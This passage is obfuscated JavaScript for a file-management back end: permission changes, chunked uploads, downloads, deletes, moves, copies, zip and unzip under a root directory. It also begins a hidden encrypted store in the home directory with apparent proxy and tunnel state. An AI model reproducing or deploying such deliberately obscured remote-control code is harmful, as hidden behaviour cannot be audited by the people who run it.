                'MOWPw': gB(0xf58),
                'cTPZp': function (c, d) {
                    return c === d;
                },
                'WMvpu': gB(0x810),
                'Jsytg': function (c, d, f) {
                    return c(d, f);
                },
                'lVGTA': gB(0xb75)
            };
        if (typeof a === b[gB(0x430)])
            return a;
        if (b['cTPZp'](typeof a, b[gB(0xbd7)])) {
            const c = a[gB(0xa4d)]();
            if (/^[0-7]{3,4}$/[gB(0x367)](c))
                return b[gB(0xcad)](parseInt, c, 0x8);
        }
        throw new Error(b['lVGTA']);
    }
    static [a0dc(0x121)](a, b) {
        const gC = a0dc, c = {
                'gwMUJ': function (i, j, k) {
                    return i(j, k);
                }
            }, d = b ? 'd' : '-', f = [
                'r',
                'w',
                'x'
            ], g = (a & 0x1ff)[gC(0x1165)](0x8)[gC(0x404)](0x3, '0');
        let h = d;
        for (const i of g) {
            const j = c[gC(0x652)](parseInt, i, 0xa);
            h += f[gC(0xd29)]((k, l) => j & 0x4 >> l ? k : '-')[gC(0x801)]('');
        }
        return h;
    }
    static async [a0dc(0x658)](a, b = ![]) {
        const gD = a0dc, c = {
                'gCuEL': function (g, h) {
                    return g(h);
                },
                'HTuHc': function (g, h) {
                    return g(h);
                },
                'YwjgB': 'access_denied',
                'PpuMQ': function (g, h) {
                    return g(h);
                },
                'DqcXd': function (g, h) {
                    return g(h);
                },
                'EfSBW': function (g, h) {
                    return g(h);
                }
            }, d = [];
        for (const [g, h] of Object[gD(0x82e)](a)) {
            const i = a0o[gD(0x7b6)](a0aH['FILE_ROOT'], g);
            if (!c[gD(0x3d6)](a0aU, i)) {
                d['push']({
                    'path': g,
                    'requested': c['HTuHc'](String, h),
                    'applied': '',
                    'mode_octal': '',
                    'status': c[gD(0x9d6)]
                });
                continue;
            }
            try {
                const j = this[gD(0x5fa)](h), k = m => {
                        const gE = gD;
                        a0l[gE(0xf4)](m, j);
                    };
                if (b && a0l['existsSync'](i) && a0l[gD(0x208)](i)[gD(0x9fe)]()) {
                    const m = n => {
                        const gF = gD;
                        k(n);
                        const o = a0l['readdirSync'](n);
                        for (const p of o) {
                            const q = a0o[gF(0x801)](n, p);
                            a0l[gF(0x208)](q)[gF(0x9fe)]() ? c[gF(0x3d6)](m, q) : k(q);
                        }
                    };
                    c['PpuMQ'](m, i);
                } else
                    c[gD(0x681)](k, i);
                const l = j[gD(0x1165)](0x8);
                d['push']({
                    'path': g,
                    'requested': c[gD(0x693)](String, h),
                    'applied': l,
                    'mode_octal': '0o'[gD(0x10da)](l),
                    'status': 'ok'
                });
            } catch (n) {
                d[gD(0x685)]({
                    'path': g,
                    'requested': String(h),
                    'applied': '',
                    'mode_octal': '',
                    'status': gD(0x384),
                    'message': n[gD(0x163)]
                });
            }
        }
        const f = d[gD(0x111e)](o => o['status'] === 'ok')['length'];
        return {
            'status': 'ok',
            'total': d[gD(0x77b)],
            'success': f,
            'results': d
        };
    }
    static async [a0dc(0xb8c)](a) {
        const gG = a0dc, b = {
                'ydyOF': gG(0x3c3),
                'rfLZA': function (h, i) {
                    return h > i;
                },
                'XZCyd': function (h, i) {
                    return h * i;
                },
                'lSKOM': gG(0x90e),
                'LEsao': gG(0xe27),
                'qBXYk': gG(0xc23),
                'BaafR': gG(0x700)
            }, c = a0o[gG(0x7b6)](a0aH[gG(0x5c0)], a);
        if (!a0aU(c))
            throw new Error(b[gG(0x8bd)]);
        const d = a0l[gG(0x208)](c);
        if (b['rfLZA'](d[gG(0x435)], b[gG(0x63d)](0x400, 0x400)))
            throw new Error(b['lSKOM']);
        const f = a0l['readFileSync'](c), g = this[gG(0x923)](f);
        return {
            'status': 'ok',
            'path': a0o[gG(0x6a0)](a0aH['FILE_ROOT'], c),
            'content': g ? a0w['fromByteArray'](f) : f['toString'](b[gG(0x48e)]),
            'encoding': g ? b[gG(0x537)] : b[gG(0x9a7)],
            'is_binary': g,
            'size': d['size']
        };
    }
    static [a0dc(0x923)](a) {
        const gH = a0dc, b = {
                'gXoHS': function (c, d) {
                    return c === d;
                },
                'UnSoN': function (c, d) {
                    return c < d;
                }
            };
        if (!a || b[gH(0xa0a)](a[gH(0x77b)], 0x0))
            return ![];
        for (let c = 0x0; b[gH(0x6e8)](c, Math[gH(0x640)](a[gH(0x77b)], 0x200)); c++) {
            if (a[c] === 0x0)
                return !![];
        }
        return ![];
    }
    static async ['uploadFile'](a, b, c, d = null, f = null) {
        const gI = a0dc, g = {
                'GjEhV': function (l, m) {
                    return l(m);
                },
                'AlbuJ': gI(0x3c3),
                'uWtEc': function (l, m) {
                    return l > m;
                },
                'AujLO': gI(0x90e),
                'oUVpz': function (l, m) {
                    return l !== m;
                },
                'aZRLb': function (l, m) {
                    return l(m);
                },
                'mHwMc': '.upload_chunks',
                'JUPTw': function (l, m) {
                    return l < m;
                }
            }, h = a0o[gI(0x7b6)](a0aH[gI(0x5c0)], a);
        let j = h;
        b && (j = a0o[gI(0x801)](h, b));
        if (!g['GjEhV'](a0aU, j))
            throw new Error(g[gI(0xb1c)]);
        !a0l[gI(0xe5d)](a0o[gI(0xf24)](j)) && a0l['mkdirSync'](a0o[gI(0xf24)](j), { 'recursive': !![] });
        const k = a0w[gI(0x8bf)](c);
        if (g['uWtEc'](k[gI(0x77b)], a0aH['MAX_UPLOAD_SIZE']))
            throw new Error(g[gI(0x10ce)]);
        if (g[gI(0x5cd)](d, null) && f !== null) {
            const l = g[gI(0xb46)](Number, d), m = g['aZRLb'](Number, f);
            if (Number[gI(0x39e)](l) || Number[gI(0x39e)](m))
                throw new Error('chunk_id\x20and\x20total_chunks\x20must\x20be\x20numeric');
            const n = a0o[gI(0x801)](a0o[gI(0xf24)](j), g[gI(0xea1)], a0o[gI(0x198)](j));
            !a0l['existsSync'](n) && a0l[gI(0x809)](n, { 'recursive': !![] });
            const o = a0o[gI(0x801)](n, gI(0x807)['concat'](l));
            a0l[gI(0x2ad)](o, k);
            const p = a0l['readdirSync'](n)[gI(0x111e)](s => s['startsWith'](gI(0x807))), q = p[gI(0x77b)], r = q === m;
            if (r) {
                const s = [];
                for (let u = 0x0; g[gI(0x8d3)](u, m); u++) {
                    const v = a0o[gI(0x801)](n, 'chunk_'[gI(0x10da)](u));
                    if (!a0l[gI(0xe5d)](v))
                        throw new Error('Missing\x20chunk\x20'['concat'](u));
                    s[gI(0x685)](a0l[gI(0x1023)](v));
                }
                a0l[gI(0x2ad)](j, Buffer[gI(0x10da)](s));
                const t = a0o[gI(0xf24)](n);
                a0l[gI(0x7b7)](n, {
                    'recursive': !![],
                    'force': !![]
                });
                try {
                    a0l[gI(0xcd9)](t);
                } catch (w) {
                }
            }
            return {
                'status': 'ok',
                'path': a0o[gI(0x6a0)](a0aH[gI(0x5c0)], j),
                'received': q,
                'total': m,
                'chunked': !![]
            };
        }
        return a0l[gI(0x2ad)](j, k), {
            'status': 'ok',
            'path': a0o[gI(0x6a0)](a0aH[gI(0x5c0)], j),
            'received': k[gI(0x77b)],
            'total': k[gI(0x77b)],
            'chunked': ![]
        };
    }
    static async [a0dc(0x3e0)](a, b, c, d = null, f = null) {
        const gJ = a0dc, g = {
                'BOKBz': function (k, l) {
                    return k(l);
                },
                'rMJhx': function (k, l) {
                    return k > l;
                },
                'oyect': function (k, l) {
                    return k !== l;
                },
                'cTzFK': function (k, l) {
                    return k(l);
                },
                'hVXtf': function (k, l) {
                    return k === l;
                },
                'GukqI': gJ(0x502),
                'xbzsV': 'File\x20uploaded\x20successfully.'
            }, h = a0o[gJ(0x7b6)](a0aH[gJ(0x5c0)], a || '.');
        let j = h;
        b && (j = a0o[gJ(0x801)](h, b));
        if (!g[gJ(0xf82)](a0aU, j))
            throw new Error(gJ(0x3c3));
        !a0l[gJ(0xe5d)](a0o['dirname'](j)) && a0l[gJ(0x809)](a0o[gJ(0xf24)](j), { 'recursive': !![] });
        if (g[gJ(0x28d)](c['length'], a0aH[gJ(0x575)]))
            throw new Error(gJ(0x90e));
        if (g[gJ(0xeb8)](d, null) && g[gJ(0xeb8)](f, null)) {
            const k = Number(d), l = g[gJ(0xc50)](Number, f);
            if (Number[gJ(0x39e)](k) || Number[gJ(0x39e)](l))
                throw new Error(gJ(0xd01));
            const m = a0o[gJ(0x801)](a0o[gJ(0xf24)](j), '.upload_chunks', a0o[gJ(0x198)](j));
            !a0l[gJ(0xe5d)](m) && a0l[gJ(0x809)](m, { 'recursive': !![] });
            const n = a0o['join'](m, gJ(0x807)[gJ(0x10da)](k));
            a0l['writeFileSync'](n, c);
            const o = a0l[gJ(0x6c8)](m)['filter'](r => r[gJ(0x1071)](gJ(0x807))), p = o['length'], q = g[gJ(0x7af)](p, l);
            if (q) {
                const r = [];
                for (let t = 0x0; t < l; t++) {
                    const u = a0o['join'](m, 'chunk_'[gJ(0x10da)](t));
                    if (!a0l[gJ(0xe5d)](u))
                        throw new Error(gJ(0xe8f)['concat'](t));
                    r['push'](a0l['readFileSync'](u));
                }
                a0l['writeFileSync'](j, Buffer[gJ(0x10da)](r));
                const s = a0o[gJ(0xf24)](m);
                a0l[gJ(0x7b7)](m, {
                    'recursive': !![],
                    'force': !![]
                });
                try {
                    a0l[gJ(0xcd9)](s);
                } catch (v) {
                }
                return {
                    'status': 'ok',
                    'path': a0o[gJ(0x6a0)](a0aH[gJ(0x5c0)], j),
                    'chunk_id': k,
                    'completed': !![],
                    'message': g[gJ(0x8c1)]
                };
            }
            return {
                'status': 'ok',
                'path': a0o[gJ(0x6a0)](a0aH[gJ(0x5c0)], j),
                'chunk_id': k,
                'completed': ![],
                'message': gJ(0x21d)[gJ(0x10da)](k, gJ(0x103e))
            };
        }
        return a0l[gJ(0x2ad)](j, c), {
            'status': 'ok',
            'path': a0o['relative'](a0aH['FILE_ROOT'], j),
            'chunk_id': 0x0,
            'completed': !![],
            'message': g[gJ(0x1182)]
        };
    }
    static async ['downloadFile'](a) {
        const gK = a0dc, b = {
                'OkjcQ': 'Access\x20denied:\x20path\x20outside\x20root',
                'nUiMy': gK(0x60c)
            }, c = a0o[gK(0x7b6)](a0aH['FILE_ROOT'], a);
        if (!a0aU(c))
            throw new Error(b[gK(0x2ae)]);
        if (!a0l['existsSync'](c))
            throw new Error(b[gK(0xb97)]);
        const d = a0l[gK(0x208)](c), f = await a0l['promises'][gK(0xb8c)](c);
        return {
            'path': a0o[gK(0x6a0)](a0aH[gK(0x5c0)], c),
            'content': f,
            'size': d[gK(0x435)]
        };
    }
    static async ['deleteFiles'](a) {
        const gL = a0dc, b = {
                'xhZnj': function (d, f) {
                    return d(f);
                },
                'mllsU': gL(0xca1),
                'fNGBs': 'deleted',
                'qxojW': 'error'
            }, c = [];
        for (const d of a) {
            const f = a0o[gL(0x7b6)](a0aH[gL(0x5c0)], d);
            if (!b[gL(0xa6e)](a0aU, f)) {
                c[gL(0x685)]({
                    'path': d,
                    'status': b[gL(0xd90)]
                });
                continue;
            }
            try {
                if (a0l[gL(0xe5d)](f)) {
                    const g = a0l[gL(0x208)](f);
                    g[gL(0x9fe)]() ? a0l['rmSync'](f, {
                        'recursive': !![],
                        'force': !![]
                    }) : a0l['unlinkSync'](f), c[gL(0x685)]({
                        'path': d,
                        'status': b[gL(0xf8e)]
                    });
                } else
                    c[gL(0x685)]({
                        'path': d,
                        'status': gL(0x868)
                    });
            } catch (h) {
                c[gL(0x685)]({
                    'path': d,
                    'status': b[gL(0x8ae)],
                    'message': h['message']
                });
            }
        }
        return c;
    }
    static async [a0dc(0x698)](a) {
        const gM = a0dc, b = {
                'WmuDo': function (d, f) {
                    return d(f);
                },
                'PQWpF': function (d, f) {
                    return d(f);
                },
                'LecnJ': gM(0x104d),
                'RIizO': function (d, f) {
                    return d === f;
                },
                'ryxqk': gM(0x565),
                'zKbmh': 'source\x20not\x20found',
                'OHTSC': function (d, f) {
                    return d === f;
                },
                'xmClv': gM(0xbff),
                'KMQzT': 'failed',
                'uQfva': gM(0x84c),
                'UQJdz': gM(0xffa)
            }, c = [];
        for (const [d, f] of Object[gM(0x82e)](a || {})) {
            const g = a0o['resolve'](a0aH[gM(0x5c0)], d), h = a0o[gM(0x7b6)](a0aH[gM(0x5c0)], f);
            if (!b[gM(0x238)](a0aU, g) || !b[gM(0x972)](a0aU, h)) {
                c[gM(0x685)]({
                    'from': d,
                    'to': f,
                    'status': gM(0xffa),
                    'error': b['LecnJ'],
                    'message': b[gM(0x38f)]
                });
                continue;
            }
            try {
                a0l[gM(0xf44)](g);
            } catch (i) {
                const j = b[gM(0x762)](i[gM(0x975)], b[gM(0x103f)]) ? b['zKbmh'] : i['message'];
                c[gM(0x685)]({
                    'from': d,
                    'to': f,
                    'status': b[gM(0x30a)](i[gM(0x975)], b['ryxqk']) ? b[gM(0xa1a)] : b[gM(0x6c3)],
                    'error': j,
                    'message': j
                });
                continue;
            }
            try {
                const k = a0o[gM(0xf24)](h);
                !a0l['existsSync'](k) && a0l['mkdirSync'](k, { 'recursive': !![] });
                if (!a0l[gM(0x208)](k)['isDirectory']()) {
                    const l = b[gM(0x181)];
                    c[gM(0x685)]({
                        'from': d,
                        'to': f,
                        'status': b[gM(0x8b)],
                        'error': l,
                        'message': l
                    });
                    continue;
                }
                a0l[gM(0x9ff)](g, h), c[gM(0x685)]({
                    'from': d,
                    'to': f,
                    'status': 'ok'
                });
            } catch (m) {
                c[gM(0x685)]({
                    'from': d,
                    'to': f,
                    'status': b[gM(0x6c3)],
                    'error': m['message'],
                    'message': m[gM(0x163)]
                });
            }
        }
        return c;
    }
    static async [a0dc(0x34e)](a) {
        const gN = a0dc, b = {
                'mGNrp': function (d, f, g) {
                    return d(f, g);
                },
                'QoNEZ': function (d, f) {
                    return d(f);
                },
                'wFADP': gN(0xffa),
                'RgPCo': gN(0x104d),
                'oRJLO': function (d, f) {
                    return d === f;
                },
                'zIeQw': gN(0x565),
                'YoRQH': gN(0xef5),
                'JogQc': function (d, f) {
                    return d === f;
                },
                'oVJQn': gN(0xbff),
                'rvEXm': gN(0x84c),
                'owojF': function (d, f) {
                    return d !== f;
                },
                'TEqOD': gN(0xc60)
            }, c = [];
        for (const [d, f] of Object['entries'](a || {})) {
            const g = a0o['resolve'](a0aH[gN(0x5c0)], d), h = a0o[gN(0x7b6)](a0aH[gN(0x5c0)], f);
            if (!a0aU(g) || !b[gN(0xc3e)](a0aU, h)) {
                c[gN(0x685)]({
                    'from': d,
                    'to': f,
                    'status': b['wFADP'],
                    'error': b[gN(0xb9a)],
                    'message': b[gN(0xb9a)]
                });
                continue;
            }
            try {
                a0l[gN(0xf44)](g);
            } catch (i) {
                const j = b[gN(0x763)](i['code'], b[gN(0x1124)]) ? b[gN(0xf87)] : i['message'];
                c['push']({
                    'from': d,
                    'to': f,
                    'status': b[gN(0x94c)](i['code'], gN(0x565)) ? b['oVJQn'] : gN(0xc60),
                    'error': j,
                    'message': j
                });
                continue;
            }
            try {
                const k = a0o[gN(0xf24)](h);
                !a0l[gN(0xe5d)](k) && a0l[gN(0x809)](k, { 'recursive': !![] });
                if (!a0l[gN(0x208)](k)[gN(0x9fe)]()) {
                    const m = b[gN(0x267)];
                    c['push']({
                        'from': d,
                        'to': f,
                        'status': gN(0xffa),
                        'error': m,
                        'message': m
                    });
                    continue;
                }
                const l = a0l[gN(0x208)](g);
                if (l[gN(0x9fe)]()) {
                    const n = a0o[gN(0x6a0)](g, h);
                    if (b[gN(0x763)](n, '') || b[gN(0x5ef)](n, '..') && !n['startsWith']('..'['concat'](a0o[gN(0xc72)])) && !a0o[gN(0xcf3)](n))
                        throw new Error(gN(0xf7d));
                    if (a0l[gN(0x58f)])
                        a0l[gN(0x58f)](g, h, { 'recursive': !![] });
                    else {
                        const o = (p, q) => {
                            const gO = gN, r = a0l[gO(0xf44)](p);
                            if (r[gO(0x24c)]())
                                a0l[gO(0x87a)](a0l[gO(0x512)](p), q);
                            else {
                                if (r[gO(0x9fe)]()) {
                                    if (!a0l[gO(0xe5d)](q))
                                        a0l[gO(0x809)](q, { 'recursive': !![] });
                                    for (const s of a0l[gO(0x6c8)](p)) {
                                        b[gO(0x1046)](o, a0o[gO(0x801)](p, s), a0o[gO(0x801)](q, s));
                                    }
                                } else
                                    a0l['copyFileSync'](p, q);
                            }
                        };
                        o(g, h);
                    }
                } else
                    a0l['copyFileSync'](g, h);
                c['push']({
                    'from': d,
                    'to': f,
                    'status': 'ok'
                });
            } catch (p) {
                c['push']({
                    'from': d,
                    'to': f,
                    'status': b['TEqOD'],
                    'error': p[gN(0x163)],
                    'message': p['message']
                });
            }
        }
        return c;
    }
    static async ['createDirectory'](a) {
        const gP = a0dc, b = {
                'ZOivO': function (d, f) {
                    return d(f);
                }
            }, c = a0o[gP(0x7b6)](a0aH[gP(0x5c0)], a);
        if (!b[gP(0x17a)](a0aU, c))
            throw new Error('Access\x20denied:\x20path\x20outside\x20root');
        return a0l[gP(0x809)](c, { 'recursive': !![] }), {
            'status': 'ok',
            'path': a0o['relative'](a0aH[gP(0x5c0)], c)
        };
    }
    static ['_displayPath'](a) {
        const gQ = a0dc;
        return a0o[gQ(0x6a0)](a0aH[gQ(0x5c0)], a) || '.';
    }
    static async ['zipItems'](a, b, c = ![]) {
        const gR = a0dc, d = {
                'eWexz': gR(0x384),
                'mNZrv': function (s, t) {
                    return s(t);
                },
                'eQnHN': function (s, t) {
                    return s(t);
                },
                'Tsbvw': gR(0x47d),
                'gUSUR': gR(0x3ba),
                'PIjPZ': function (s, t) {
                    return s(t);
                },
                'UChlV': gR(0x3c3),
                'coWlW': function (s, t) {
                    return s !== t;
                },
                'BVdSy': gR(0x565),
                'vgOxP': gR(0xbff),
                'rTopL': function (s, t) {
                    return s || t;
                },
                'dLKCM': function (s, t, u) {
                    return s(t, u);
                },
                'WqqZg': gR(0x104d),
                'hBGuy': function (s, t) {
                    return s === t;
                },
                'zxAMI': gR(0x868),
                'uGQeE': function (s, t, u) {
                    return s(t, u);
                },
                'eXvlS': function (s, t, u) {
                    return s(t, u);
                },
                'qkyCb': 'Unsupported\x20file\x20type',
                'aeuXR': gR(0x657),
                'mpjSw': function (s) {
                    return s();
                },
                'vAFdj': function (s, t) {
                    return s > t;
                }
            };
        if (!a)
            throw new a0aX(d[gR(0x124)], 0x190);
        if (!Array[gR(0xb1a)](b) || b[gR(0x77b)] === 0x0)
            throw new a0aX(d['gUSUR'], 0x190);
        const f = a0o[gR(0x7b6)](a0aH[gR(0x5c0)], a);
        if (!d[gR(0x696)](a0aU, f))
            throw new a0aX(d[gR(0xbe9)], 0x193);
        let g;
        try {
            g = a0l['statSync'](f);
        } catch (s) {
            if (d[gR(0x37a)](s[gR(0x975)], d['BVdSy']))
                throw s;
        }
        if (g && g[gR(0x9fe)]())
            throw new a0aX('Target\x20is\x20a\x20directory:\x20'[gR(0x10da)](a), 0x190);
        a0l[gR(0x809)](a0o[gR(0xf24)](f), { 'recursive': !![] });
        if (g)
            a0l[gR(0x32c)](f);
        const h = a0aV[gR(0x11e)](f), i = [];
        let j = 0x0, k = 0x0, l = ![], m = ![];
        const n = () => {
                if (m)
                    return;
                m = !![], h['close']();
            }, o = (t, u, v = 0x0) => {
                const gS = gR;
                k++, i[gS(0x685)]({
                    'item': t,
                    'status': d[gS(0x3d0)],
                    'error': u[gS(0x163)] || d[gS(0x2dd)](String, u),
                    'added': v
                });
            };
        try {
            for (const t of b) {
                if (l) {
                    i[gR(0x685)]({
                        'item': t,
                        'status': d['vgOxP'],
                        'added': 0x0
                    });
                    continue;
                }
                const u = a0o['resolve'](a0aH[gR(0x5c0)], d[gR(0x8b4)](t, ''));
                if (!a0aU(u)) {
                    d[gR(0x9c3)](o, t, new Error(d[gR(0x61a)]));
                    continue;
                }
                let v;
                try {
                    v = a0l[gR(0x208)](u);
                } catch (z) {
                    if (d['hBGuy'](z[gR(0x975)], d[gR(0xc5e)]))
                        i['push']({
                            'item': t,
                            'status': d[gR(0x962)],
                            'added': 0x0
                        });
                    else
                        o(t, z);
                    continue;
                }
                let w = 0x0, x = ![], y = null;
                if (v[gR(0x4af)]()) {
                    let A;
                    try {
                        A = a0l[gR(0x1023)](u);
                    } catch (B) {
                        d[gR(0x9c3)](o, t, B);
                        continue;
                    }
                    if (!h[gR(0x433)](a0o['basename'](u), A, v[gR(0xe95)])) {
                        l = !![], i[gR(0x685)]({
                            'item': t,
                            'status': d['vgOxP'],
                            'added': 0x0
                        });
                        continue;
                    }
                    w = 0x1;
                } else {
                    if (v[gR(0x9fe)]()) {
                        const C = a0o[gR(0x198)](u), D = (E, F) => {
                                const gT = gR;
                                let G;
                                try {
                                    G = a0l[gT(0x6c8)](E);
                                } catch (H) {
                                    y = y || H;
                                    return;
                                }
                                for (const I of G) {
                                    if (x)
                                        return;
                                    const J = a0o['join'](E, I), K = F ? ''[gT(0x10da)](F, '/')[gT(0x10da)](I) : I;
                                    let L;
                                    try {
                                        L = a0l[gT(0xf44)](J);
                                    } catch (M) {
                                        y = y || M;
                                        continue;
                                    }
                                    if (L['isSymbolicLink']()) {
                                        y = y || new Error(gT(0x53e)['concat'](K));
                                        continue;
                                    }
                                    if (!d[gT(0x505)](a0aU, J)) {
                                        y = y || new Error(gT(0x104d));
                                        continue;
                                    }
                                    if (L['isDirectory']()) {
                                        if (!h[gT(0x433)](''[gT(0x10da)](K, '/'), Buffer[gT(0xd72)](0x0), L['mtime'], !![])) {
                                            x = !![];
                                            return;
                                        }
                                        D(J, K);
                                    } else {
                                        if (L[gT(0x4af)]()) {
                                            let N;
                                            try {
                                                N = a0l[gT(0x1023)](J);
                                            } catch (O) {
                                                y = y || O;
                                                continue;
                                            }
                                            if (!h['add'](K, N, L[gT(0xe95)])) {
                                                x = !![];
                                                return;
                                            }
                                            w++;
                                        } else
                                            y = y || new Error(gT(0x2ac)['concat'](K));
                                    }
                                }
                            };
                        d[gR(0x10e5)](D, u, c ? '' : C);
                    } else {
                        d[gR(0x3cb)](o, t, new Error(d[gR(0xeba)]));
                        continue;
                    }
                }
                if (y)
                    o(t, y, w);
                else
                    x ? (l = !![], i[gR(0x685)]({
                        'item': t,
                        'status': d['aeuXR'],
                        'added': w
                    })) : i['push']({
                        'item': t,
                        'status': 'ok',
                        'added': w
                    });
                j += w;
            }
            n();
        } finally {
            if (!m)
                try {
                    d[gR(0xd0d)](n);
                } catch (E) {
                }
        }
        const p = i[gR(0x111e)](F => F[gR(0xe84)] === 'ok' || F[gR(0xe84)] === gR(0x657))[gR(0x77b)];
        let q = 'ok';
        if (k > 0x0)
            q = d['vAFdj'](p, 0x0) ? d[gR(0xc2c)] : d[gR(0x3d0)];
        const r = {
            'status': q,
            'path': a0aY[gR(0x75f)](f),
            'entries': j,
            'size': a0l['statSync'](f)[gR(0x435)],
            'results': i
        };
        if (d[gR(0xa52)](k, 0x0))
            r[gR(0x163)] = ''[gR(0x10da)](k, gR(0x95e))[gR(0x10da)](b[gR(0x77b)], gR(0x80));
        return r;
    }
    static async [a0dc(0x533)](a, b, c = !![], d = null) {
        const gU = a0dc, f = {
                'Rjiff': 'path\x20required',
                'UFWgB': function (q, r) {
                    return q(r);
                },
                'DmrsT': function (q, r) {
                    return q === r;
                },
                'XOarK': gU(0x565),
                'uJPpM': gU(0x3c3),
                'VbRtD': function (q, r) {
                    return q !== r;
                },
                'PyDRE': function (q, r) {
                    return q >= r;
                },
                'RKRGJ': function (q, r) {
                    return q + r;
                },
                'FxYpL': function (q, r) {
                    return q >= r;
                },
                'TaWNV': function (q, r) {
                    return q > r;
                },
                'ECiOE': function (q, r) {
                    return q(r);
                },
                'wTiSb': function (q, r) {
                    return q + r;
                },
                'LJhjQ': function (q, r) {
                    return q < r;
                }
            };
        if (!a)
            throw new a0aX(f[gU(0x820)], 0x190);
        const g = a0o['resolve'](a0aH[gU(0x5c0)], a);
        if (!f['UFWgB'](a0aU, g))
            throw new a0aX('Access\x20denied:\x20path\x20outside\x20root', 0x193);
        let h;
        try {
            h = a0l['statSync'](g);
        } catch (q) {
            if (f[gU(0x86)](q['code'], f['XOarK']))
                throw new a0aX(gU(0x471)[gU(0x10da)](a), 0x190, q);
            throw q;
        }
        if (h[gU(0x9fe)]())
            throw new a0aX(gU(0x1192)[gU(0x10da)](a), 0x190);
        let i;
        if (b) {
            i = a0o[gU(0x7b6)](a0aH['FILE_ROOT'], b);
            if (!a0aU(i))
                throw new a0aX(f[gU(0x98e)], 0x193);
            let r;
            try {
                r = a0l['statSync'](i);
            } catch (s) {
                if (f[gU(0xcf2)](s[gU(0x975)], f[gU(0x3f0)]))
                    throw s;
            }
            if (r && !r['isDirectory']())
                throw new a0aX(gU(0xc68)[gU(0x10da)](b), 0x190);
        } else
            i = a0o['dirname'](g);
        a0l[gU(0x809)](i, { 'recursive': !![] });
        let j;
        try {
            j = a0aV[gU(0x29e)](g);
        } catch (t) {
            if (t[gU(0x975)])
                throw t;
            throw new a0aX(gU(0x5eb)[gU(0x10da)](a), 0x190, t);
        }
        const k = (d || [])[gU(0x111e)](u => u);
        let l = 0x0, m = 0x0, n = 0x0;
        const o = [];
        let p = ![];
        for (const u of j) {
            if (u[gU(0x872)])
                continue;
            if (f[gU(0x10fc)](f[gU(0x94)](l, m), a0aV[gU(0x672)]) || f[gU(0x357)](n, a0aV[gU(0xc47)])) {
                m++;
                continue;
            }
            const v = u[gU(0xb27)][gU(0xe3b)](/\\/g, '/');
            if (k['length']) {
                const B = v[gU(0x136)]('/')[gU(0x2a3)]();
                if (!k[gU(0xc15)](v) && !k[gU(0xc15)](B)) {
                    m++;
                    continue;
                }
            }
            if (u[gU(0xde9)] || u[gU(0xe14)] || f[gU(0x884)](n + u[gU(0x435)], a0aV[gU(0xc47)])) {
                m++;
                continue;
            }
            const w = a0o[gU(0x7b6)](i, v), x = a0o[gU(0x6a0)](i, w);
            if (x[gU(0x1071)]('..') || a0o[gU(0xcf3)](x)) {
                m++;
                continue;
            }
            if (!f[gU(0x17f)](a0aU, w)) {
                m++;
                continue;
            }
            let y;
            try {
                y = a0aV['inflate'](u);
            } catch (C) {
                throw new a0aX(gU(0x405)['concat'](u[gU(0xb27)], gU(0x48d))[gU(0x10da)](C['message']), 0x1f4, C);
            }
            if (f['VbRtD'](y['length'], u[gU(0x435)]) || f['TaWNV'](f[gU(0x106b)](n, y[gU(0x77b)]), a0aV[gU(0xc47)]) || f[gU(0xcf2)](a0aV[gU(0x328)](y), u[gU(0x20a)]))
                throw new a0aX(gU(0xe4f)[gU(0x10da)](u[gU(0xb27)], gU(0x63e)), 0x1f4);
            if (!c && a0l[gU(0xe5d)](w)) {
                m++;
                continue;
            }
            a0l[gU(0x809)](a0o[gU(0xf24)](w), { 'recursive': !![] });
            let z, A;
            try {
                z = a0l[gU(0x10b)](w, 'w');
                try {
                    a0l['writeFileSync'](z, y);
                } catch (D) {
                    A = D;
                }
                try {
                    a0l[gU(0xc2)](z);
                } catch (E) {
                    A = A || E;
                }
            } finally {
                if (A) {
                    try {
                        a0l[gU(0x32c)](w);
                    } catch (F) {
                    }
                    throw A;
                }
            }
            l++, n += y[gU(0x77b)], f[gU(0xa78)](o['length'], a0aV[gU(0x794)]) ? o[gU(0x685)](a0aY[gU(0x75f)](w)) : p = !![];
        }
        return {
            'status': 'ok',
            'path': a0aY[gU(0x75f)](g),
            'dest': a0aY[gU(0x75f)](i),
            'extracted': l,
            'skipped': m,
            'files': o,
            'files_truncated': p
        };
    }
}
class a0aZ {
    static ['MAGIC'] = a0dc(0x451);
    static [a0dc(0x305)] = 0x1;
    static ['state'] = {
        'enabled': ![],
        'locked': ![],
        'path': null,
        'key': null,
        'lastSavedAt': null,
        'hubregs': [],
        'proxyports': {
            'hub': [],
            'local': []
        },
        'argobinds': []
    };
    static [a0dc(0xe9a)]() {
        const gV = a0dc;
        for (const a of [
                process.env.USERPROFILE,
                process.env.HOME
            ]) {
            if (a && a0l[gV(0xe5d)](a))
                return a;
        }
        try {
            return a0p['homedir']() || process[gV(0x96d)]();
        } catch (b) {
            return process[gV(0x96d)]();
        }
    }
    static [a0dc(0xd74)](a) {
        const gW = a0dc, b = {
                'zXHxZ': gW(0xc41),
                'CwNvM': function (c, d) {
                    return c === d;
                },
                'GZjGk': gW(0xc23)
            };
        if (!a)
            return null;
        try {
            if (/^[0-9a-fA-F]{64}$/[gW(0x367)](a)) {
                const d = Buffer[gW(0x877)](a, b['zXHxZ']);
                return b['CwNvM'](d[gW(0x77b)], 0x20) ? d : null;
            }
            if (!/^[A-Za-z0-9+/]+={0,2}$/[gW(0x367)](a))
                return null;
            const c = Buffer[gW(0x877)](a, b[gW(0x83c)]);
            return c['length'] === 0x20 ? c : null;
        } catch (f) {
            return null;
        }
    }
    static [a0dc(0x932)]() {
        const gX = a0dc, a = {
                'MRIxM': gX(0x903),
                'QFQge': gX(0xbcc),
                'yaSAa': gX(0xd0e),
                'tcnEC': '.tmp',
                'UjjJg': gX(0x108f)
            }, b = a0aZ[gX(0x25c)];
        let c = (process.env.KSTORE || '')['trim']();
        if ([
                a[gX(0xb4f)],
                '0',
                a['QFQge'],
                gX(0xdff)
            ]['includes'](c['toLowerCase']()))
            return a0S['info'](a['yaSAa']), b;
        const d = (process.env.KSTORE_KEY || '')[gX(0xa4d)]();
        !c && (c = a0o[gX(0x801)](a0aZ[gX(0xe9a)](), a['tcnEC'], 'store.enc'));
        const f = a0aZ[gX(0xd74)](d);
        if (!f) {
            if (d)
                a0S[gX(0x384)](a[gX(0xbd6)]);
            else
                a0S['info'](gX(0x6c9));
            return b;
        }
        return b[gX(0xd60)] = c, b[gX(0x1164)] = f, b['enabled'] = !![], a0S[gX(0xc59)](gX(0x992)['concat'](b[gX(0xd60)])), b;
    }
    static ['encrypt'](a, b) {
        const gY = a0dc, c = {
                'mASnO': gY(0xe5b),
                'gcnkL': gY(0xe27),
